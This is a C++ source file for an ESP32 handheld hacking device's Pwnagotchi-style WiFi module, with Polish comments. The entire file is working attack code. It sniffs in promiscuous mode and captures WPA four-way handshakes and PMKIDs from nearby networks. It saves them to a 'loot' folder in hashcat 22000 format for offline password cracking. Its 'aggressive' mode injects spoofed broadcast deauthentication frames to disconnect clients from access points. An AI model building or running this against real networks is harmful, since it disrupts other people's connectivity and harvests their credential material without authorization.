#include "modules/wifi/Pwnagotchi.h"

#include <SD.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <cstring>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "core/TargetStore.h"
#include "hal/Hal.h"
#include "ui/Theme.h"
#include "ui/Ui.h"

// Override surowej kontroli ramek jest w Deauth.cpp (globalny) — pozwala na 80211_tx.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t);

namespace boruta {

namespace {

portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;
constexpr int kRing = 64;

struct BcnObs { uint8_t bssid[6]; char ssid[33]; };
struct StaObs { uint8_t client[6]; uint8_t bssid[6]; };
struct PmkObs { uint8_t ap[6]; uint8_t sta[6]; uint8_t pmkid[16]; };

BcnObs g_bcn[kRing]; volatile int g_bcnH = 0, g_bcnT = 0;
StaObs g_sta[kRing]; volatile int g_staH = 0, g_staT = 0;
PmkObs g_pmk[kRing]; volatile int g_pmkH = 0, g_pmkT = 0;

// Sloty 4-way (M1+M2) per (AP,STA). done -> do opróżnienia w pętli głównej.
struct Slot {
  bool used, m1, done;
  uint8_t ap[6], sta[6];
  uint8_t anonce[32], mic[16], eapol[256]; int eapolLen;
};
constexpr int kSlots = 8;
Slot g_slots[kSlots];

inline uint16_t be16(const uint8_t* p) { return (p[0] << 8) | p[1]; }
inline bool isMulticast(const uint8_t* a) { return (a[0] & 0x01) != 0; }
inline bool isZero(const uint8_t* a) { for (int i = 0; i < 6; ++i) if (a[i]) return false; return true; }

int findSlot(const uint8_t* ap, const uint8_t* sta) {         // w sekcji krytycznej
  int freeIdx = -1;
  for (int i = 0; i < kSlots; ++i) {
    if (g_slots[i].used) {
      if (!memcmp(g_slots[i].ap, ap, 6) && !memcmp(g_slots[i].sta, sta, 6)) return i;
    } else if (freeIdx < 0) freeIdx = i;
  }
  if (freeIdx < 0) return -1;
  Slot& s = g_slots[freeIdx];
  memset(&s, 0, sizeof(s));
  s.used = true; memcpy(s.ap, ap, 6); memcpy(s.sta, sta, 6);
  return freeIdx;
}

void parseBeacon(const uint8_t* p, int len) {
  if (len < 38) return;
  const uint8_t* bssid = p + 16;
  int off = 36;                                               // IE za nagłówkiem beacona
  while (off + 2 <= len) {
    uint8_t id = p[off], l = p[off + 1];
    if (off + 2 + l > len) break;
    if (id == 0) {                                            // SSID
      if (l == 0 || l > 32) return;
      int next = (g_bcnH + 1) % kRing;
      if (next != g_bcnT) {
        memcpy(g_bcn[g_bcnH].bssid, bssid, 6);
        memcpy(g_bcn[g_bcnH].ssid, p + off + 2, l);
        g_bcn[g_bcnH].ssid[l] = 0;
        g_bcnH = next;
      }
      return;
    }
    off += 2 + l;
  }
}

void parseData(const uint8_t* p, int len) {
  if (len < 24) return;
  uint8_t fc0 = p[0], b1 = p[1];
  bool toDS = b1 & 0x01, fromDS = b1 & 0x02;
  const uint8_t* a1 = p + 4; const uint8_t* a2 = p + 10;
  const uint8_t *ap, *sta;
  if (toDS && !fromDS)      { ap = a1; sta = a2; }
  else if (!toDS && fromDS) { ap = a2; sta = a1; }
  else return;
  if (isMulticast(sta) || isZero(sta) || isMulticast(ap)) return;

  // klient
  int sn = (g_staH + 1) % kRing;
  if (sn != g_staT) { memcpy(g_sta[g_staH].client, sta, 6); memcpy(g_sta[g_staH].bssid, ap, 6); g_staH = sn; }

  // EAPOL (offsety jak w Handshake — zweryfikowane na sprzęcie)
  int hdr = 24; if (fc0 & 0x80) hdr += 2;                     // QoS
  const uint8_t* d = p + hdr; int dlen = len - hdr;
  if (dlen < 8) return;
  if (!(d[0] == 0xAA && d[1] == 0xAA && d[2] == 0x03 && d[6] == 0x88 && d[7] == 0x8E)) return;
  const uint8_t* e = d + 8; int elen = dlen - 8;
  if (elen < 4 || e[1] != 3) return;
  const uint8_t* key = e + 4; int keylen = elen - 4;
  if (keylen < 99) return;
  uint16_t info = be16(key + 1);
  const uint8_t* nonce = key + 13;
  const uint8_t* mic = key + 81;
  uint16_t kdLen = be16(key + 97);
  const uint8_t* kd = key + 99;
  bool micSet = info & 0x0100, ack = info & 0x0080;

  int si = findSlot(ap, sta);
  if (ack && !micSet) {                                       // M1
    if (si >= 0) { memcpy(g_slots[si].anonce, nonce, 32); g_slots[si].m1 = true; }
    for (int i = 0; i + 22 <= kdLen && i + 22 <= keylen - 99; ++i) {   // KDE: DD len +20B; memcpy czyta kd[i+6..i+21]
      if (kd[i] == 0xDD && kd[i+2]==0x00 && kd[i+3]==0x0F && kd[i+4]==0xAC && kd[i+5]==0x04) {
        int pn = (g_pmkH + 1) % kRing;
        if (pn != g_pmkT) {
          memcpy(g_pmk[g_pmkH].ap, ap, 6); memcpy(g_pmk[g_pmkH].sta, sta, 6);
          memcpy(g_pmk[g_pmkH].pmkid, kd + i + 6, 16); g_pmkH = pn;
        }
        break;
      }
    }
  } else if (!ack && micSet) {                                // M2
    if (si >= 0 && g_slots[si].m1 && !g_slots[si].done) {
      memcpy(g_slots[si].mic, mic, 16);
      int cp = elen > 256 ? 256 : elen;
      memcpy(g_slots[si].eapol, e, cp);
      if (cp >= 4 + 81 + 16) memset(g_slots[si].eapol + 4 + 81, 0, 16);   // wyzeruj MIC
      g_slots[si].eapolLen = cp;
      g_slots[si].done = true;
    }
  }
}

void promiscCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  auto* pk = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* p = pk->payload;
  int len = pk->rx_ctrl.sig_len;
  if (len < 24) return;
  uint8_t ftype = (p[0] >> 2) & 0x03, subtype = (p[0] >> 4) & 0x0F;
  portENTER_CRITICAL(&g_mux);
  if (type == WIFI_PKT_MGMT && ftype == 0 && subtype == 8) parseBeacon(p, len);
  else if (type == WIFI_PKT_DATA) parseData(p, len);
  portEXIT_CRITICAL(&g_mux);
}

String hexStr(const uint8_t* p, int n) {
  static const char* h = "0123456789abcdef";
  String s; s.reserve(n * 2);
  for (int i = 0; i < n; ++i) { s += h[p[i] >> 4]; s += h[p[i] & 0xF]; }
  return s;
}

String capturePath(const String& ssid, const uint8_t* bssid) {
  String s;
  for (size_t i = 0; i < ssid.length() && s.length() < 16; ++i) {
    char c = ssid[i];
    s += (isalnum((unsigned char)c) || c == '-' || c == '_') ? c : '_';
  }
  if (s.isEmpty()) s = "net";
  char tail[8]; snprintf(tail, sizeof(tail), "%02X%02X%02X", bssid[3], bssid[4], bssid[5]);
  return String(BORUTA_DIR_LOOT) + "/hs_" + s + "_" + tail + ".22000";
}

}  // namespace

void Pwnagotchi::onEnter() {
  WiFi.mode(WIFI_MODE_STA);
  esp_wifi_start();
  portENTER_CRITICAL(&g_mux);
  g_bcnH = g_bcnT = g_staH = g_staT = g_pmkH = g_pmkT = 0;
  for (int i = 0; i < kSlots; ++i) g_slots[i].used = false;
  portEXIT_CRITICAL(&g_mux);

  wifi_promiscuous_filter_t f = {};
  f.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&f);
  esp_wifi_set_promiscuous_rx_cb(&promiscCb);
  esp_wifi_set_promiscuous(true);
  channel_ = 1;
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);

  loadCaptured();
  startMs_ = lastHop_ = lastDraw_ = millis();
  hs_ = pmkids_ = 0; pending_.clear();
}

void Pwnagotchi::onExit() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  // Zostaw sterownik WiFi w czystym, znanym trybie STA. Bez tego następny moduł
  // (np. Fake AP / Evil Twin -> WIFI_AP) startował z stanu "promiscuous dopiero
  // co wyłączony", co potrafiło wywrócić przejście do AP (sporadyczny crash).
  WiFi.mode(WIFI_STA);
}

void Pwnagotchi::loadCaptured() {
  captured_.clear();
  if (!Hal::instance().sdReady()) return;
  String path = String(BORUTA_DIR_LOOT) + "/pwn_captured.txt";
  File f = SD.open(path, FILE_READ);
  if (!f) return;
  while (f.available() && captured_.size() < 512) {
    String line = f.readStringUntil('\n'); line.trim();
    if (line.length() < 12) continue;
    std::array<uint8_t, 6> b; bool ok = true;
    for (int i = 0; i < 6; ++i) {
      auto hx = [](char c) -> int { c = tolower(c);
        return (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 : -1; };
      int hi = hx(line[i * 2]), lo = hx(line[i * 2 + 1]);
      if (hi < 0 || lo < 0) { ok = false; break; }
      b[i] = (uint8_t)((hi << 4) | lo);
    }
    if (ok) captured_.push_back(b);
  }
  f.close();
}

bool Pwnagotchi::alreadyCaptured(const uint8_t* bssid) const {
  for (auto& b : captured_) if (!memcmp(b.data(), bssid, 6)) return true;
  return false;
}

void Pwnagotchi::markCaptured(const uint8_t* bssid) {
  std::array<uint8_t, 6> b; memcpy(b.data(), bssid, 6);
  captured_.push_back(b);
  if (!Hal::instance().sdReady()) return;
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String path = String(BORUTA_DIR_LOOT) + "/pwn_captured.txt";
  File f = SD.open(path, FILE_APPEND);
  if (!f && Hal::instance().sdRemount()) f = SD.open(path, FILE_APPEND);
  if (f) { f.println(hexStr(bssid, 6)); f.close(); }
}

void Pwnagotchi::drain(uint32_t now) {
  auto& store = TargetStore::instance();
  for (;;) {                                                  // beacony -> SSID/AP
    BcnObs o; bool have = false;
    portENTER_CRITICAL(&g_mux);
    if (g_bcnT != g_bcnH) { o = g_bcn[g_bcnT]; g_bcnT = (g_bcnT + 1) % kRing; have = true; }
    portEXIT_CRITICAL(&g_mux);
    if (!have) break;
    TargetAP ap; memcpy(ap.bssid, o.bssid, 6); ap.ssid = o.ssid; ap.channel = channel_;
    store.upsertAP(ap);
  }
  for (;;) {                                                  // klienci
    StaObs o; bool have = false;
    portENTER_CRITICAL(&g_mux);
    if (g_staT != g_staH) { o = g_sta[g_staT]; g_staT = (g_staT + 1) % kRing; have = true; }
    portEXIT_CRITICAL(&g_mux);
    if (!have) break;
    store.upsertStation(o.client, o.bssid, 0);
  }
  for (;;) {                                                  // PMKID -> pending
    PmkObs o; bool have = false;
    portENTER_CRITICAL(&g_mux);
    if (g_pmkT != g_pmkH) { o = g_pmk[g_pmkT]; g_pmkT = (g_pmkT + 1) % kRing; have = true; }
    portEXIT_CRITICAL(&g_mux);
    if (!have) break;
    if (alreadyCaptured(o.ap) || pending_.size() >= 32) continue;
    Pending pe{}; pe.pmkid = true; memcpy(pe.ap, o.ap, 6); memcpy(pe.sta, o.sta, 6); memcpy(pe.pmk, o.pmkid, 16);
    pending_.push_back(pe);
  }
  // sloty 4-way gotowe -> pending
  for (int i = 0; i < kSlots; ++i) {
    Pending pe{}; bool have = false;
    portENTER_CRITICAL(&g_mux);
    if (g_slots[i].used && g_slots[i].done) {
      pe.pmkid = false; memcpy(pe.ap, g_slots[i].ap, 6); memcpy(pe.sta, g_slots[i].sta, 6);
      memcpy(pe.anonce, g_slots[i].anonce, 32); memcpy(pe.mic, g_slots[i].mic, 16);
      pe.eapolLen = g_slots[i].eapolLen; memcpy(pe.eapol, g_slots[i].eapol, pe.eapolLen > 0 ? pe.eapolLen : 0);
      g_slots[i].used = false; have = true;
    }
    portEXIT_CRITICAL(&g_mux);
    if (have && !alreadyCaptured(pe.ap) && pending_.size() < 32) pending_.push_back(pe);
  }
}

void Pwnagotchi::resolvePending(uint32_t now) {
  auto& store = TargetStore::instance();
  for (size_t i = 0; i < pending_.size();) {
    Pending& pe = pending_[i];
    String ssid = store.ssidForBssid(pe.ap);
    if (ssid.isEmpty() || alreadyCaptured(pe.ap)) {
      if (alreadyCaptured(pe.ap)) { pending_.erase(pending_.begin() + i); continue; }
      ++i; continue;                                          // czekaj na SSID (beacon)
    }
    String essid = hexStr((const uint8_t*)ssid.c_str(), ssid.length());
    String line;
    if (pe.pmkid)
      line = "WPA*01*" + hexStr(pe.pmk, 16) + "*" + hexStr(pe.ap, 6) + "*" + hexStr(pe.sta, 6) + "*" + essid + "***";
    else
      line = "WPA*02*" + hexStr(pe.mic, 16) + "*" + hexStr(pe.ap, 6) + "*" + hexStr(pe.sta, 6) + "*" +
             essid + "*" + hexStr(pe.anonce, 32) + "*" + hexStr(pe.eapol, pe.eapolLen) + "*00";

    if (Hal::instance().sdReady()) {
      Hal::instance().ensureDir(BORUTA_DIR_LOOT);
      String path = capturePath(ssid, pe.ap);
      File f = SD.open(path, FILE_APPEND);
      if (!f && Hal::instance().sdRemount()) f = SD.open(path, FILE_APPEND);
      if (f) { f.println(line); f.close(); }
    }
    if (pe.pmkid) ++pmkids_; else ++hs_;
    markCaptured(pe.ap);
    lastSsid_ = ssid;
    lastCapMs_ = now;
    Hal::instance().notifyLoot();
    pending_.erase(pending_.begin() + i);
  }
}

void Pwnagotchi::aggressiveDeauth(uint32_t now) {
  if (!aggressive_ || now - lastDeauth_ < 2500) return;
  auto& store = TargetStore::instance();
  // znajdź AP na bieżącym kanale, z klientami, jeszcze nie złapany
  for (auto& ap : store.aps()) {
    if (ap.channel != channel_) continue;
    if (alreadyCaptured(ap.bssid)) continue;
    if (store.stationCountFor(ap.bssid) == 0) continue;
    static uint8_t fr[26] = {0xC0,0x00,0x00,0x00, 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
                             0,0,0,0,0,0, 0,0,0,0,0,0, 0x00,0x00, 0x07,0x00};
    memcpy(fr + 10, ap.bssid, 6); memcpy(fr + 16, ap.bssid, 6);
    for (int i = 0; i < 4; ++i) esp_wifi_80211_tx(WIFI_IF_STA, fr, sizeof(fr), false);
    lastDeauth_ = now;
    return;                                                   // jeden AP na turę
  }
}

void Pwnagotchi::handleKey(const InputEvent& ev) {
  if (ev.key == Key::Back) { if (mgr_) mgr_->pop(); return; }
  if (ev.key == Key::Left || ev.key == Key::Right ||
      (ev.key == Key::Char && (ev.ch == 'a' || ev.ch == ' '))) {
    aggressive_ = !aggressive_;
    if (mgr_) mgr_->invalidate();
  }
}

const char* Pwnagotchi::face() const {
  uint32_t now = millis();
  if (lastCapMs_ && now - lastCapMs_ < 3000) return "(^o^)";   // właśnie złapał
  if (aggressive_ && now - lastDeauth_ < 1500) return "(>_<)"; // atakuje
  if (now - startMs_ < 2000) return "(._.)";                   // start
  if (TargetStore::instance().aps().empty()) return "(-_-)";   // nuda
  return "(o_o)";                                              // skan
}

void Pwnagotchi::tick(uint32_t now) {
  if (now - lastHop_ > 2500) {                                 // hop kanałów
    channel_ = (channel_ % 13) + 1;
    esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
    lastHop_ = now;
  }
  drain(now);
  resolvePending(now);
  aggressiveDeauth(now);
  if (now - lastDraw_ > 500) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

void Pwnagotchi::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  auto& store = TargetStore::instance();
  ui::drawStatusBar(g, "WiFi / Pwnagotchi", hal.sdReady(), hal.batteryLevel(), hal.isCharging());

  const int top = theme::STATUS_H + 2;
  g.setTextSize(1); g.setTextDatum(top_left);

  // twarz (duża)
  g.setTextSize(2);
  g.setTextColor(aggressive_ ? theme::DANGER : theme::OK, theme::BG);
  g.drawString(face(), 8, top + 2);
  g.setTextSize(1);

  // czas + kanal (prawa góra)
  uint32_t up = (millis() - startMs_) / 1000;
  char hud[20]; snprintf(hud, sizeof(hud), "CH%-2d  %02lu:%02lu", channel_,
                         (unsigned long)(up / 60), (unsigned long)(up % 60));
  g.setTextColor(theme::DIM, theme::BG); g.setTextDatum(top_right);
  g.drawString(hud, BORUTA_SCREEN_W - 4, top + 4);
  g.setTextDatum(top_left);

  int y = top + 24;
  auto field = [&](const char* l, const String& v, uint16_t c, int x) {
    g.setTextColor(theme::DIM, theme::BG); g.drawString(l, x, y);
    String s = v; while (s.length() < 6) s += ' ';
    g.setTextColor(c, theme::BG); g.drawString(s, x + 34, y);
  };
  field("AP", String((int)store.aps().size()), theme::FG, 6);
  field("STA", String((int)store.stations().size()), theme::FG, 120); y += 13;
  field("HS", String(hs_), hs_ ? theme::OK : theme::DIM, 6);
  field("PMKID", String(pmkids_), pmkids_ ? theme::OK : theme::DIM, 120); y += 13;
  field("Total", String((int)captured_.size()), captured_.size() ? theme::OK : theme::DIM, 6);
  field("Czeka", String((int)pending_.size()), pending_.size() ? theme::WARN : theme::DIM, 120); y += 13;

  // ostatnia złapana sieć
  g.setTextColor(theme::DIM, theme::BG); g.drawString("Ost.", 6, y);
  String ls = lastSsid_.length() ? lastSsid_ : String("-");
  if (ls.length() > 26) ls = ls.substring(0, 26);
  while (ls.length() < 27) ls += ' ';
  g.setTextColor(theme::ACCENT, theme::BG); g.drawString(ls, 44, y); y += 13;

  // tryb
  g.setTextColor(theme::DIM, theme::BG); g.drawString("Tryb", 6, y);
  g.setTextColor(aggressive_ ? theme::DANGER : theme::OK, theme::BG);
  String mode = aggressive_ ? "AGRESYWNY (deauth)" : "PASYWNY";
  while (mode.length() < 20) mode += ' ';
  g.drawString(mode, 44, y); y += 13;

  g.setTextColor(theme::WARN, theme::BG);
  ui::drawKeyHints(g, "[`]Wstecz|[,/./spc]Tryb");
}

}  // namespace boruta
